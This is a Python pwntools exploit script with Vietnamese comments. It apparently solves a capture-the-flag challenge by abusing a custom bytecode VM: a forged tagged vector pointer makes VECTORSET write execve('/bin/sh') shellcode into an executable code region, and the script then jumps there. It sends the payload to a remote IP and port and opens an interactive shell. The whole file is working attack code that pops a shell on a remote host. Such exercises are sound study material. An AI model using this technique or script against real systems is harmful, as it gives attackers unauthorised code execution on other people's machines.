from pwn import *
import struct

def instr(opcode, immediate=0):
    return struct.pack('<Q', opcode) + struct.pack('<Q', immediate)

# 1. Các Opcode thần thánh
LOAD      = 0x010ad000
VECTORSET = 0x05ec5000
FORGET    = 0x049e7000

# Địa chỉ win function (Vùng RWX)
TARGET_CODE = 0x08008570 

# Fake Vector: Tag=2, Ptr=0x8008568 => Tagged=0x800856a
# VECTORSET ghi vào: [ptr_untagged + 8 + idx*8]
# Với idx=0, nó ghi đúng vào 0x08008570
FAKE_VEC = 0x800856a

# 2. Shellcode mở Shell (Không dùng stack để tránh crash)
# execve("/bin/sh", 0, 0)
shellcode = asm('''
    mov rax, 0x68732f6e69622f
    push rax
    mov rdi, rsp
    xor rsi, rsi
    xor rdx, rdx
    mov rax, 59
    syscall
''', arch='amd64')

# 3. Xây dựng Bytecode
payload = b''

# Chuyển Shellcode thành các khối 8-byte để ghi vào bộ nhớ
for i in range(0, len(shellcode), 8):
    chunk = shellcode[i:i+8].ljust(8, b'\x90')
    val = struct.unpack('<Q', chunk)[0]
    idx = i // 8
    
    payload += instr(LOAD, FAKE_VEC)     # Đẩy Vector giả
    payload += instr(LOAD, idx << 2)     # Đẩy Index (tagged integer)
    payload += instr(LOAD, val)          # Đẩy mã máy
    payload += instr(VECTORSET)          # Ghi vào vùng code!
    payload += instr(FORGET)             # Dọn stack

# Cuối cùng: Nhảy vào địa chỉ ta vừa ghi đè để chạy Shell
payload += instr(TARGET_CODE)

# 4. Tấn công
io = remote('143.198.163.4', 1900)
print("[*] Đang gửi ROPchain thần thánh...")
io.send(payload)

# KÍCH HOẠT: Gửi tín hiệu EOF
io.shutdown('send')

print("[+] Shell đã mở! Hãy gõ 'ls' rồi 'cat flag'...")
io.interactive()